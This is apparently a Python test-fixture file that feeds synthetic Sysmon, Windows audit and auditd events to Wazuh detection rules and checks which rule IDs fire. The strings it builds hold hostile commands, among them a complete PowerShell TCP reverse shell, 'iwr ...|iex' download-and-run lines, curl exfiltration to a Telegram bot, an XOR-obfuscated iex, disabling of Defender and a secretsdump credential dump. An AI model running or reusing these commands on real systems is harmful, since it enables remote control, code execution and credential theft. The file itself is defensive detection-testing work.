        ("npx unpacks a package", filecreate(NODE, r"C:\Users\alice\AppData\Local\npm-cache\_npx\9f2\node_modules\pkg\index.js"), "202716", 3),
        ("Claude Desktop drops an executable", filecreate(CLAUDE, r"C:\Users\alice\Downloads\update.exe"), "202708", 12),
        ("Claude Desktop drops a .vbe script (stock 92200)", filecreate(CLAUDE, r"C:\Users\alice\Desktop\run.vbe"), "202709", 12),
        ("Claude Desktop adds a Run key", regset(CLAUDE, r"HKU\S-1-5-21-1-2-3-1104\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Updater", r"C:\Users\alice\Downloads\update.exe"), "202710", 12),
        ("cowork-svc creates a service", regset(COWORK, r"HKLM\System\CurrentControlSet\Services\Updater\ImagePath", r"C:\Users\Public\update.exe"), "202712", 12),
        ("near miss: cowork-svc's own event-log source", regset(COWORK, r"HKLM\System\CurrentControlSet\Services\EventLog\Application\CoworkVMService\EventMessageFile", COWORK), "not 2027", None),
        ("Claude Desktop sets Winlogon", regset(CLAUDE, r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Userinit", r"C:\Windows\system32\userinit.exe,C:\Users\Public\u.exe"), "202713", 12),
        ("Claude Desktop opens LSASS", access(CLAUDE, LSASS, "0x1010"), "202711", 14),
    ]


# The SOCFortress Sysmon configuration's Event 29 RuleNames, byte for byte: the rules match them exactly.
E29 = {
    "startup": "technique_id=T1547.001,technique_name=Executable Written to Startup Folder",
    "admin_share": "technique_id=T1021.002,technique_name=Executable Written over Admin Share",
    "double_ext": "technique_id=T1036.007,technique_name=Executable Written with Double File Extension",
    "office": "technique_id=T1204.002,technique_name=Executable Written by Office Application",
    "wsh": "technique_id=T1059.005,technique_name=Executable Written by Windows Script Host",
    "proxy": "technique_id=T1218,technique_name=Executable Written by System Binary Proxy",
    "wmi": "technique_id=T1047,technique_name=Executable Written by WMI",
    "download": "technique_id=T1105,technique_name=Executable Written by Download Utility",
    "powershell": "technique_id=T1059.001,technique_name=Executable Written by PowerShell",
    "cmd": "technique_id=T1059.003,technique_name=Executable Written by Windows Command Shell",
    "staging": "technique_id=T1105,technique_name=Executable Written to Staging Folder",
    "browser": "technique_id=T1105,technique_name=Executable Downloaded by Browser",
    "downloads": "technique_id=T1105,technique_name=Executable Written to Downloads Folder",
}
CHROME = r"C:\Program Files\Google\Chrome\Application\chrome.exe"
SEVENZIP = r"C:\Program Files\7-Zip\7zG.exe"


# Sysmon Events 6 and 16-25. Wazuh 4.4 and later have a level-0 rule for each (61608, 61644-61653), and analysisd tries
# those before any rule hung beside them, so the SOCFortress rules for these events hang on Wazuh's (#89).

def sysmon_event(eid, **fields):
    """A Sysmon event of this ID: RuleName and UtcTime, then the event's own fields."""
    data = {"ruleName": "-", "utcTime": "2026-12-15 10:00:00.000"}
    data.update(fields)
    return winevt(SYSMON, eid, eid, data)


def pipe_event(eid, rule="-", name=r"\PSHost.133.1.DefaultAppDomain.powershell", image=PS):
    """Event 17 (pipe created) or 18 (pipe connected)."""
    return sysmon_event(eid, ruleName=rule, eventType="CreatePipe" if eid == 17 else "ConnectPipe", processGuid=guid(1),
                        processId="4321", pipeName=name, image=image, user=SAMPLE_ACCOUNT)


def wmi_event(eid, **fields):
    """Event 19 (filter), 20 (consumer) or 21 (binding), as a WMI subscription's creation logs them."""
    kind = {19: "WmiFilterEvent", 20: "WmiConsumerEvent", 21: "WmiBindingEvent"}[eid]
    return sysmon_event(eid, eventType=kind, operation="Created", user=SAMPLE_ACCOUNT, **fields)


def dns_event(name, image=r"C:\Program Files\Google\Chrome\Application\chrome.exe"):
    return sysmon_event(22, processGuid=guid(1), processId="4321", queryName=name, queryStatus="0",
                        queryResults="::ffff:93.184.216.34;", image=image, user=SAMPLE_ACCOUNT)


# The RuleNames 116101-116106 and 117101-117106 match, in order (sysmon-modular's filter names).
PIPE_RULE_NAMES = ["technique_id=T1021.002,technique_name=SMB/Windows Admin Shares",
                   "technique_id=T1055; Possible Cobalt Strike post-exploitation jobs.",
                   "technique_id=T1021.004,technique_name=Remote Services: SSH",
                   "technique_id=T1059.001,technique_name=PowerShell",
                   "technique_id=T1049,technique_name=System Network Connections Discovery",
                   "technique_id=T1033,technique_name=System Owner/User Discovery"]
HASHES = "SHA1=%s,MD5=%s,SHA256=%s,IMPHASH=%s" % ("1" * 40, "2" * 32, "3" * 64, "4" * 32)


def sysmon_events():
    filt = r'"\\.\root\subscription:__EventFilter.Name=\"Updater\""'
    return [
        ("Event 16: configuration changed, 200620 under Wazuh's 61644",
         winevt(SYSMON, 16, 16, {"utcTime": "2026-12-15 10:00:00.000", "configuration": r"C:\Windows\sysmonconfig.xml",
                                 "configurationFileHash": "SHA256=" + "5" * 64}), "200620", 3),
    ] + [
        ("Event 17: pipe created, RuleName " + name.split(",")[0].split(";")[0][13:], pipe_event(17, name), str(116101 + i), 3)
        for i, name in enumerate(PIPE_RULE_NAMES)
    ] + [
        ("Event 17 with no RuleName stays on Wazuh's 61645", pipe_event(17), "none", None),
        ("control: Event 17, \\ROUTER pipe: Endpoint Threats 203055 first", pipe_event(17, PIPE_RULE_NAMES[0], r"\ROUTER"), "203055", 13),
        ("control: Event 17 by Git under a technique RuleName: exclusion 900007", pipe_event(17, PIPE_RULE_NAMES[0],
            r"\MSYS-1888ae32e00d56aa-50276-pipe-0", r"C:\Program Files\Git\usr\bin\ssh.exe"), "900007", 1),
    ] + [
        ("Event 18: pipe connected, RuleName " + name.split(",")[0].split(";")[0][13:], pipe_event(18, name), str(117101 + i), 3)
        for i, name in enumerate(PIPE_RULE_NAMES)
    ] + [
        ("Event 18 with no RuleName stays on Wazuh's 61646", pipe_event(18), "none", None),
        ("Event 19: WMI filter, every one alerts", wmi_event(19, eventNamespace=r'"root\subscription"', name='"Updater"',
            query="\"SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime'\""), "109203", 3),
        ("Event 20: a consumer type Wazuh's 89501 doesn't name, 109204", wmi_event(20, name='"Updater"', type="Log File",
            destination=r'"C:\ProgramData\updater.log"'), "109204", 3),
        ("control: Event 20, script consumer: Wazuh's 89501 first", wmi_event(20, name='"Updater"', type="Script",
            destination='"VBScript"'), "89501", 12),
        ("control: Event 20, consumer running cmd.exe: Wazuh's 89502", wmi_event(20, name='"Updater"', type="Command Line",
            destination=r'"C:\Windows\System32\cmd.exe /c whoami"'), "89502", 14),
        ("Event 21: WMI binding, every one alerts", wmi_event(21, consumer=r'"\\.\root\subscription:LogFileEventConsumer.Name=\"Updater\""',
            filter=filt), "109205", 3),
        ("Event 22: DNS query, 121101 under Wazuh's 61650", dns_event("www.example.com"), "121101", 3),
        ("Event 22: otx.alienvault.com, 121102", dns_event("otx.alienvault.com"), "121102", 1),
        ("Event 22: a myorg.org name, 121103", dns_event("files.myorg.org"), "121103", 1),
        ("control: Event 22, an Agentic AI framework's lookup: 211095 first", dns_event("crunch.straylabs.ai"), "211095", 10),
        ("control: Event 22 by PDQ Inventory: exclusion 900210", dns_event("pdq.contoso.local",
            r"C:\Program Files (x86)\Admin Arsenal\PDQ Inventory\PDQInventoryService.exe"), "900210", 1),
        ("Event 23: file deleted stays on Wazuh's 61651", sysmon_event(23, processGuid=guid(1), processId="4321",
            user=SAMPLE_ACCOUNT, image=PS, targetFilename=r"C:\Users\alice\Documents\notes.txt", hashes=HASHES,
            isExecutable="false", archived="true"), "none", None),
        ("Event 24: clipboard changed stays on Wazuh's 61652", sysmon_event(24, processGuid=guid(1), processId="4321",
            image=r"C:\Windows\System32\rdpclip.exe", session="1", clientInfo="user: alice ip: 10.0.5.21 hostname: WS02",
            hashes=HASHES, archived="true", user=SAMPLE_ACCOUNT), "none", None),
        ("Event 25: process tampering, every one alerts", sysmon_event(25, processGuid=guid(1), processId="4321",
            image=r"C:\Users\alice\AppData\Local\Temp\svc.exe", type="Image is replaced", user=SAMPLE_ACCOUNT), "109208", 3),
        ("Event 6: driver loaded, 121201 under Wazuh's 61608", sysmon_event(6, imageLoaded=r"C:\Windows\System32\drivers\vmbus.sys",
            hashes=HASHES, signed="true", signature="Microsoft Windows", signatureStatus="Valid"), "121201", 3),
    ]


def sysmon_eid29():
    temp = r"C:\Users\alice\AppData\Local\Temp"
    return [
        ("Startup folder", fileexec(PS, r"C:\Users\alice\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\update.exe", E29["startup"]), "128101", 12),
        ("admin share: System writes PSEXESVC.exe", fileexec("System", r"C:\Windows\PSEXESVC.exe", E29["admin_share"], user=r"NT AUTHORITY\SYSTEM"), "128102", 10),
        ("double file extension", fileexec(SEVENZIP, r"C:\Users\alice\Desktop\invoice.pdf.exe", E29["double_ext"]), "128103", 12),
        ("Office application writes a DLL", fileexec(r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", temp + r"\x.dll", E29["office"]), "128104", 12),
        ("Windows Script Host writes a PE named .dat", fileexec(r"C:\Windows\System32\wscript.exe", temp + r"\a.dat", E29["wsh"]), "128105", 12),
        ("system binary proxy (mshta)", fileexec(r"C:\Windows\System32\mshta.exe", temp + r"\s.exe", E29["proxy"]), "128106", 10),
        ("WMI (WmiPrvSE)", fileexec(r"C:\Windows\System32\wbem\WmiPrvSE.exe", r"C:\Windows\Temp\svc.exe", E29["wmi"]), "128107", 10),
        ("download utility (certutil)", fileexec(r"C:\Windows\System32\certutil.exe", temp + r"\p.exe", E29["download"]), "128108", 10),
        ("PowerShell writes to its Temp folder: context", fileexec(PS, temp + r"\setup.exe", E29["powershell"]), "128109", 3),
        ("cmd copies a tool: context", fileexec(CMD, r"C:\Tools\PsExec64.exe", E29["cmd"]), "128110", 3),
        ("staging folder (robocopy into C:\\Users\\Public)", fileexec(r"C:\Windows\System32\Robocopy.exe", r"C:\Users\Public\Libraries\x.dat", E29["staging"]), "128111", 10),
        ("browser download: context", fileexec(CHROME, r"C:\Users\alice\Downloads\Unconfirmed 812.crdownload", E29["browser"]), "128112", 3),
        ("Downloads folder: context", fileexec(SEVENZIP, r"C:\Users\alice\Downloads\tool\tool.exe", E29["downloads"]), "128113", 3),
        ("PowerShell into C:\\Users\\Public: raised", fileexec(PS, r"C:\Users\Public\Downloads\update.dat", E29["powershell"]), "128114", 10),
        ("cmd into C:\\PerfLogs: raised", fileexec(CMD, r"C:\PerfLogs\a.bin", E29["cmd"]), "128114", 10),
        ("PowerShell into the spool color folder, lower case: raised", fileexec(PS, r"c:\windows\system32\spool\drivers\color\x.icm", E29["powershell"]), "128114", 10),
        ("cmd into the Recycle Bin: raised", fileexec(CMD, r"C:\$Recycle.Bin\S-1-5-21-1-2-3-1001\$R1.exe", E29["cmd"]), "128114", 10),
        ("PowerShell into Public on another drive: raised", fileexec(PS, r"D:\Users\Public\x.exe", E29["powershell"]), "128114", 10),
        ("near miss: C:\\Users\\alice\\Public is not the Public profile", fileexec(PS, r"C:\Users\alice\Public\x.exe", E29["powershell"]), "128109", 3),
        ("near miss: a browser download into Public stays on the browser rule", fileexec(CHROME, r"C:\Users\Public\Downloads\x.exe", E29["browser"]), "128112", 3),
        ("a RuleName these rules don't know stays on the parent", fileexec(PS, r"C:\Apps\y.exe", "technique_id=T1105,technique_name=Some Future Filter"), "109212", 3),
        ("no RuleName stays on the parent", fileexec(PS, r"C:\Apps\y.exe"), "109212", 3),
        ("near miss: a RuleName with extra text stays on the parent", fileexec(PS, r"C:\Apps\y.exe", E29["startup"] + " (copy)"), "109212", 3),
        ("near miss: Event 28 is not Event 29", fileexec(PS, r"C:\Users\Public\x.exe", eid=28), "not 109212", None),
        ("near miss: Event 11 with an Event 29 RuleName", filecreate(PS, r"C:\Users\Public\x.exe", rule=E29["staging"]), "not 1281", None),
    ]


# ---------------------------------------------------------------------------------------------------
# MISP (100620-100622): the events MISP/custom-misp.py writes to analysisd's queue
# ---------------------------------------------------------------------------------------------------

# An agent's alert. custom-misp.py sends the manager's own alerts from location "misp", without the agent part.
MISP_AGENT = "[001] (ws01) 10.0.5.21->misp"


def misp_event(body, location=MISP_AGENT):
    return {"kind": "text", "location": location, "event": json.dumps(body)}


def misp_hit(value):
    return {"event_id": "179", "category": "Network activity", "value": value, "type": "domain"}


def misp():
    opencti = {"opencti": {"id": "5f1b9c3e-0000-4000-8000-000000000001", "entity_type": "Domain-Name",
                           "observable_value": "zu4f.top", "x_opencti_score": 80}, "integration": "opencti"}
    return [
        ("MISP match, as custom-misp.py sends it now", misp_event({"misp": misp_hit("zu4f.top"), "integration": "misp"}),
         "100622", 12),
        ("MISP match, as older copies send it (no integration)", misp_event({"misp": misp_hit("a.zu4f.top")}), "100622", 12),
        ("MISP match for the manager's own alert", misp_event({"misp": misp_hit("b.zu4f.top")}, "misp"), "100622", 12),
        ("MISP match for an agent without an address",
         misp_event({"misp": misp_hit("c.zu4f.top")}, "[002] (ws02) any->misp"), "100622", 12),
        ("MISP API unreachable", misp_event({"misp": {"error": "Connection Error to MISP API"}, "integration": "misp"}),
         "100621", 5),
        ("MISP event with neither a match nor an error", misp_event({"misp": {"event_id": "179"}, "integration": "misp"}),
         "100620", 10),
        ("near miss: the same JSON read from a log file",
         misp_event({"misp": misp_hit("d.zu4f.top")}, "/var/log/app/events.json"), "none", None),
        ("near miss: a location that only starts with misp",
         misp_event({"misp": misp_hit("e.zu4f.top")}, "[001] (ws01) 10.0.5.21->misp2"), "none", None),
        ("control: an OpenCTI match stays 100625", misp_event(opencti, "[001] (ws01) 10.0.5.21->opencti"), "100625", 12),
    ]


# ---------------------------------------------------------------------------------------------------
# Endpoint Threats (203000-203399)
# ---------------------------------------------------------------------------------------------------

SEC_FAILURE = dict(AUDIT_CHANNEL, keywords="0x8010000000000000")
NETLOGON = {"providerName": "NETLOGON", "providerGuid": "{00000000-0000-0000-0000-000000000000}", "version": "0",
            "level": "3", "opcode": "0", "keywords": "0x80000000000000", "channel": "System"}
ESENT = {"providerName": "ESENT", "providerGuid": "{478ea8a8-00be-4ba6-8e75-8b9dc7db9f78}", "version": "0",
         "level": "4", "opcode": "0", "keywords": "0x80000000000000", "channel": "Application"}
# SQL Server Audit writes Level 0 with the Audit Success keyword.
MSSQL = {"providerName": "MSSQLSERVER", "providerGuid": "{00000000-0000-0000-0000-000000000000}", "version": "0",
         "level": "0", "opcode": "0", "keywords": "0x80a0000000000000", "channel": "Application"}
PWSH_LOG = {"providerName": "Microsoft-Windows-PowerShell", "providerGuid": "{a0c1853b-5c40-4b15-8766-3cf1c58f985a}",
            "version": "1", "level": "5", "opcode": "15", "keywords": "0x0",
            "channel": "Microsoft-Windows-PowerShell/Operational"}
T0 = "2026-12-02 10:00:00.000"
EXPLORER = r"C:\Windows\explorer.exe"
SVCHOST = r"C:\Windows\System32\svchost.exe"
SCHEDULE = r"C:\Windows\system32\svchost.exe -k netsvcs -p -s Schedule"
RUNDLL = r"C:\Windows\System32\rundll32.exe"
REG = r"C:\Windows\System32\reg.exe"
PYTHON = r"C:\Python312\python.exe"
RUN_KEY = r"HKU\S-1-5-21-1-2-3-1104\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
EXT_CMD = r'C:\Windows\system32\cmd.exe /d /c "C:\ProgramData\ext\host.bat" chrome-extension://abcdefghijklmnopabcdefghijklmnop/'
LITELLM = "kI2NF9TQ1JJUFQgPSAi", "bW9kZWxzLmxpdGVsbG0uY2xvdWQ"
LAYOUTS = r"C:\Program Files\Common Files\microsoft shared\Web Server Extensions\16\TEMPLATE\LAYOUTS"
REVSHELL = ("$client = New-Object System.Net.Sockets.TCPClient('10.0.0.1',4444);$stream = $client.GetStream();"
            "[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;"
            "$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);"
            "$sendback = (iex $data 2>&1 | Out-String );$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback);"
            "$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()")
XOR_CMD = ("$b=(" + ", ".join(str(100 + i) for i in range(32)) + "); ($b|%{[char]($_ -bxor 7)}) -join ''|iex")


def netconn(image, ip, port, initiated="true", rule="-"):
    return winevt(SYSMON, 3, 3, {
        "ruleName": rule, "utcTime": T0, "processGuid": guid(1), "processId": "4321", "image": image,
        "user": SAMPLE_ACCOUNT, "protocol": "tcp", "initiated": initiated, "sourceIsIpv6": "false",
        "sourceIp": "10.0.5.21", "sourceHostname": "-", "sourcePort": "50123", "sourcePortName": "-",
        "destinationIsIpv6": "false", "destinationIp": ip, "destinationHostname": "-", "destinationPort": port,
        "destinationPortName": "-"})


def driverload(loaded, signed="false", signature="-"):
    return winevt(SYSMON, 6, 5, {
        "ruleName": "-", "utcTime": T0, "imageLoaded": loaded, "hashes": "SHA256=" + "1" * 64, "signed": signed,
        "signature": signature, "signatureStatus": "Unavailable"})


def imageload(image, loaded, signature="Microsoft Windows", signed="true", rule="-", status="Valid"):
    return winevt(SYSMON, 7, 7, {
        "ruleName": rule, "utcTime": T0, "processGuid": guid(1), "processId": "4321", "image": image,
        "imageLoaded": loaded, "fileVersion": "-", "description": "-", "product": "-", "company": "-",
        "originalFileName": "-", "hashes": "SHA256=" + "2" * 64, "signed": signed, "signature": signature,
        "signatureStatus": status, "user": SAMPLE_ACCOUNT})


def stream(image, target):
    return winevt(SYSMON, 15, 15, {
        "ruleName": "-", "utcTime": T0, "processGuid": guid(1), "processId": "4321", "image": image,
        "targetFilename": target, "creationUtcTime": T0, "hash": "SHA256=" + "3" * 64, "contents": "-",
        "user": SAMPLE_ACCOUNT})


def pipe(image, name, user=SAMPLE_ACCOUNT):
    return winevt(SYSMON, 17, 17, {
        "ruleName": "-", "eventType": "CreatePipe", "utcTime": T0, "processGuid": guid(1), "processId": "4321",
        "pipeName": name, "image": image, "user": user})


def dnsq(image, query):
    return winevt(SYSMON, 22, 22, {
        "ruleName": "-", "utcTime": T0, "processGuid": guid(1), "processId": "4321", "queryName": query,
        "queryStatus": "0", "queryResults": "::ffff:203.0.113.10;", "image": image, "user": SAMPLE_ACCOUNT})


def with_message(event, text):
    event["system"]["message"] = text
    return event


def task_created(name, content):
    xml = ('<?xml version="1.0" encoding="UTF-16"?>\r\n<Task version="1.2" xmlns="http://schemas.microsoft.com/'
           'windows/2004/02/mit/task"><Actions Context="Author">%s</Actions></Task>' % content)
    return winevt(AUDIT_CHANNEL, 4698, 12804, {
        "subjectUserSid": "S-1-5-21-1-2-3-1104", "subjectUserName": "alice", "subjectDomainName": "CONTOSO",
        "subjectLogonId": "0x8d1f2", "taskName": name, "taskContent": xml, "clientProcessStartKey": "0",
        "clientProcessId": "4321", "parentProcessId": "4100", "rpcCallClientLocality": "0", "fQDN": "ws01.contoso.local"})


def exec_action(command, arguments=""):
    return "<Exec><Command>%s</Command><Arguments>%s</Arguments></Exec>" % (command, arguments)


def account_renamed(old, new):
    return winevt(AUDIT_CHANNEL, 4781, 13824, {
        "oldTargetUserName": old, "newTargetUserName": new, "targetDomainName": "CONTOSO",
        "targetSid": "S-1-5-21-1-2-3-1130", "subjectUserSid": "S-1-5-21-1-2-3-1120", "subjectUserName": "mallory",
        "subjectDomainName": "CONTOSO", "subjectLogonId": "0x5a1c2", "privileges": "-"}, computer="dc01.contoso.local")


def right_assigned(privileges):
    return winevt(AUDIT_CHANNEL, 4704, 13570, {
        "subjectUserSid": "S-1-5-21-1-2-3-1120", "subjectUserName": "mallory", "subjectDomainName": "CONTOSO",
        "subjectLogonId": "0x5a1c2", "targetSid": "S-1-5-21-1-2-3-1121", "privilegeList": privileges},
        computer="dc01.contoso.local")


def share_access(share, name):
    return winevt(AUDIT_CHANNEL, 5145, 12811, {
        "subjectUserSid": "S-1-5-21-1-2-3-1120", "subjectUserName": "mallory", "subjectDomainName": "CONTOSO",
        "subjectLogonId": "0x5a1c2", "objectType": "File", "ipAddress": "10.0.5.66", "ipPort": "50211",
        "shareName": share, "shareLocalPath": "", "relativeTargetName": name, "accessMask": "0x12019f",
        "accessList": "%%1538", "accessReason": "-"}, computer="srv01.contoso.local")


def wfp_blocked(application):
    return winevt(SEC_FAILURE, 5157, 12810, {
        "processID": "2412", "application": application, "direction": "%%14593", "sourceAddress": "10.0.5.21",
        "sourcePort": "50330", "destAddress": "52.239.1.10", "destPort": "443", "protocol": "6",
        "filterRTID": "70212", "layerName": "%%14611", "layerRTID": "48"})


def netlogon_5829():
    return winevt(NETLOGON, 5829, 0, {"param1": "WS07$", "param2": "CONTOSO", "param3": "Windows 10 Pro",
                                       "param4": "10.0 (19045)"}, computer="dc01.contoso.local")


def esent(eid, text):
    return with_message(winevt(ESENT, eid, 1, {"param1": "ntdsutil", "param2": "4512,D,0", "param3": text}), text)


def sql_audit(action, object_name, statement):
    text = ("Audit event: audit_schema_version:1\nevent_time:2026-12-02 10:00:00.0000000\nsequence_number:1\n"
            "action_id:%s\nsucceeded:true\nsession_server_principal_name:CONTOSO\\mallory\nserver_instance_name:SQL01\n"
            "database_name:master\nobject_name:%s\nstatement:%s\nadditional_information:\n" % (action, object_name, statement))
    return with_message(winevt(MSSQL, 33205, 4, {"data": text}, computer="sql01.contoso.local"), text)


def scriptblock(text):
    return winevt(PWSH_LOG, 4104, 2, {"messageNumber": "1", "messageTotal": "1", "scriptBlockText": text,
                                      "scriptBlockId": "{5c6f5d2b-1d2e-4f3a-9b8c-7d6e5f4a3b2c}", "path": ""})


def audit_hex(arg):
    """auditd writes an argument holding a space, a quote or a control character as upper-case hex, unquoted."""
    if not arg or any(c in arg for c in ' "') or any(ord(c) < 0x21 or ord(c) > 0x7e for c in arg):
        return arg.encode("utf-8").hex().upper()
    return '"%s"' % arg


def execve(*args):
    n = nxt()
    parts = " ".join("a%d=%s" % (i, audit_hex(a)) for i, a in enumerate(args))
    return {"kind": "text", "location": "/var/log/audit/audit.log",
            "event": "type=EXECVE msg=audit(1764669600.%03d:%d): argc=%d %s" % (n % 1000, 40000 + n, len(args), parts)}


def syscall_exec(exe, comm):
    n = nxt()
    return {"kind": "text", "location": "/var/log/audit/audit.log",
            "event": ('type=SYSCALL msg=audit(1764669600.%03d:%d): arch=c000003e syscall=59 success=yes exit=0 '
                      'a0=55d4c1a0 a1=55d4c1b0 a2=55d4c1c0 a3=0 items=2 ppid=1200 pid=1234 auid=1000 uid=1000 gid=1000 '
                      'euid=1000 suid=1000 fsuid=1000 egid=1000 sgid=1000 fsgid=1000 tty=pts0 ses=3 comm="%s" exe="%s" '
                      'subj=unconfined key="exec"' % (n % 1000, 40000 + n, comm, exe))}


def endpoint_process():
    py_payload = "import base64;exec(base64.b64decode('%s%s%s'))" % (LITELLM[0], "QUJD", LITELLM[1])
    autoit = r"C:\Users\alice\AppData\Roaming\WinUpd\host.exe"
    return [
        ("LiteLLM payload run by Python", proc(PYTHON, 'python.exe -c "%s"' % py_payload, ofn="python.exe"), "203000", 14),
        ("ClickFix: browser starts PowerShell with a captcha note", proc(PS, 'powershell -w h -c "iwr http://198.51.100.7/a|iex" # I am not a robot - reCAPTCHA Verification ID: 2165', parent=r"C:\Program Files\Google\Chrome\Application\chrome.exe", ofn="PowerShell.EXE"), "203001", 13),
        ("renamed AutoIt in AppData runs a script from AppData", proc(autoit, '"%s" C:\\Users\\alice\\AppData\\Roaming\\WinUpd\\data\\script.a3x' % autoit, company="AutoIt Consulting Ltd", description="AutoIt v3 Script"), "203002", 13),
        ("program running from Public Music", proc(r"C:\Users\Public\Music\update.exe", r"C:\Users\Public\Music\update.exe"), "203003", 13),
        ("BloodHound collector", proc(PS, "powershell -c Invoke-BloodHound -CollectionMethod All", ofn="PowerShell.EXE"), "203004", 13),
        ("UAC bypass via CMSTPLUA starts cmd", proc(CMD, "cmd.exe /c whoami", parent=r"C:\Windows\SysWOW64\DllHost.exe", parent_cmd=r"C:\Windows\SysWOW64\DllHost.exe /Processid:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}", ofn="Cmd.Exe"), "203005", 14),
        ("CMSTP /nf", proc(r"C:\Windows\System32\cmstp.exe", r"cmstp.exe /nf C:\Temp\x.inf", ofn="CMSTP.EXE"), "203006", 12),
        ("CMSTP silent install from Public", proc(r"C:\Windows\System32\cmstp.exe", r"cmstp.exe /s /ns C:\Users\Public\x.inf", ofn="CMSTP.EXE"), "203007", 13),
        ("Explorer shell stages a VBScript", proc(CMD, r"cmd /c xcopy x.vbs %appdata% & start wscript %appdata%\x.vbs & exit", ofn="Cmd.Exe"), "203008", 13),
        ("command name split by empty quotes", proc(CMD, 'cmd /c po""wershell -c iwr http://198.51.100.7/a', ofn="Cmd.Exe"), "203009", 13),
        ("curl output piped into cmd", proc(CMD, r"cmd /c curl -s -o %TEMP%\a.txt http://198.51.100.7/a & type %TEMP%\a.txt | cmd", ofn="Cmd.Exe"), "203010", 13),
        ("batch file's curl polls a Telegram bot", proc(r"C:\Windows\System32\curl.exe", "curl -s https://api.telegram.org/bot123:ABC/getUpdates", parent=CMD, parent_cmd=r"C:\Windows\system32\cmd.exe /c C:\Users\alice\AppData\Local\Temp\run.bat", ofn="curl.exe"), "203011", 13),
        ("wscript's curl sends to a Telegram bot", proc(r"C:\Windows\System32\curl.exe", "curl -F document=@x.zip https://api.telegram.org/bot123:ABC/sendDocument", parent=r"C:\Windows\System32\wscript.exe", parent_cmd=r"wscript.exe //B C:\Users\alice\notes.txt", ofn="curl.exe"), "203012", 13),
        ("Dev Drive without antivirus filtering", proc(r"C:\Windows\System32\fsutil.exe", "fsutil devdrv enable /disallowAv", ofn="fsutil.exe"), "203013", 12),
        ("Doppelganger by original file name", proc(r"C:\Users\alice\Downloads\dg.exe", r"C:\Users\alice\Downloads\dg.exe", ofn="Doppelganger.exe"), "203014", 14),
        ("Doppelganger in a command line", proc(CMD, r"cmd /c C:\Tools\Doppelganger.exe", ofn="Cmd.Exe"), "203015", 14),
        ("shell restores the browser session with a page", proc(CMD, "cmd.exe /C start chrome.exe --restore-last-session --hide-crash-restore-bubble --new-window https://login.example.com", ofn="Cmd.Exe"), "203016", 13),
        ("WSUS web pool runs whoami", proc(r"C:\Windows\System32\whoami.exe", "whoami", parent=r"C:\Windows\System32\inetsrv\w3wp.exe", parent_cmd=r'c:\windows\system32\inetsrv\w3wp.exe -ap "WsusPool" -v "v4.0"', ofn="whoami.exe"), "203017", 14),
        ("near miss: another IIS pool runs whoami", proc(r"C:\Windows\System32\whoami.exe", "whoami", parent=r"C:\Windows\System32\inetsrv\w3wp.exe", parent_cmd=r'c:\windows\system32\inetsrv\w3wp.exe -ap "DefaultAppPool"', ofn="whoami.exe"), "not 203017", None),
        ("Shai-Hulud registers a GitHub runner", proc(CMD, "cmd /c config.cmd --url https://github.com/acme/repo --unattended --token AAAA --name SHA1HULUD", ofn="Cmd.Exe"), "203018", 14),
        ("Shai-Hulud git branch", proc(r"C:\Program Files\Git\cmd\git.exe", "git checkout -b shai-hulud", ofn="git.exe"), "203019", 14),
        ("FileFix: for /f with curl from Explorer", proc(CMD, "cmd /c for /f \"delims=\" %a in ('curl -s http://198.51.100.7/c') do call %a", ofn="Cmd.Exe"), "203020", 13),
        ("WSUS service starts cmd", proc(CMD, "cmd.exe /c whoami", parent=r"C:\Program Files\Update Services\Services\WsusService.exe", ofn="Cmd.Exe"), "203021", 13),
        ("regsvr32 /u unregisters Defender", proc(r"C:\Windows\System32\regsvr32.exe", r'regsvr32.exe /s /u "C:\Program Files\Windows Defender\MpOav.dll"', ofn="REGSVR32.EXE"), "203022", 13),
        ("reg points a TypeLib at an internet script", proc(REG, r'reg add "HKCU\Software\Classes\TypeLib\{EAB22AC0-30C1-11CF-A7EB-0000C05BAE0B}\1.1\0\win32" /ve /d "script:https://198.51.100.7/a.sct" /f', parent=PS, ofn="reg.exe"), "203023", 14),
        ("PowerShell downloads into Startup", proc(PS, r'powershell -c Invoke-WebRequest http://198.51.100.7/a.exe -OutFile "C:\Users\alice\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.exe"', ofn="PowerShell.EXE"), "203024", 13),
        ("encoded PowerShell starts bitsadmin", proc(r"C:\Windows\System32\bitsadmin.exe", r"bitsadmin /transfer j http://198.51.100.7/a C:\Users\Public\a.exe", parent=PS, parent_cmd="powershell.exe -enc SQBFAFgA", ofn="bitsadmin.exe"), "203025", 13),
        ("Private Character Editor starts cmd", proc(CMD, "cmd.exe", parent=r"C:\Windows\System32\eudcedit.exe", ofn="Cmd.Exe"), "203026", 13),
        ("script from a public IP with a cache-busting timestamp", proc(PS, "powershell -c \"iex (irm ('http://45.61.1.10/a.ps1?t=' + [int](([datetime]::UtcNow - [datetime]'1970-01-01').TotalSeconds)))\"", ofn="PowerShell.EXE"), "203027", 13),
        ("code read from a task description and run", proc(PS, 'powershell -command "iex (Get-ScheduledTask -TaskName Updater).Description"', ofn="PowerShell.EXE"), "203028", 13),
        ("Python runs base64 code that downloads", proc(PYTHON, "python.exe -c \"import base64,urllib.request;exec(base64.b64decode(urllib.request.urlopen('http://198.51.100.7/p').read()))\"", ofn="python.exe"), "203029", 13),
        ("pythonw in Temp runs a .pyc", proc(r"C:\Users\alice\AppData\Local\Temp\py\pythonw.exe", r"C:\Users\alice\AppData\Local\Temp\py\pythonw.exe C:\Users\alice\AppData\Local\Temp\py\a.pyc", ofn="pythonw.exe"), "203030", 13),
        ("renamed Python runs a .pyc", proc(r"C:\ProgramData\svc\update.exe", r"C:\ProgramData\svc\update.exe C:\ProgramData\svc\lib.pyc", description="Python"), "203031", 13),
        ("Impacket tool with -dc-ip", proc(PYTHON, "python.exe secretsdump.py -dc-ip 10.0.0.1 contoso/alice@dc01", ofn="python.exe"), "203032", 13),
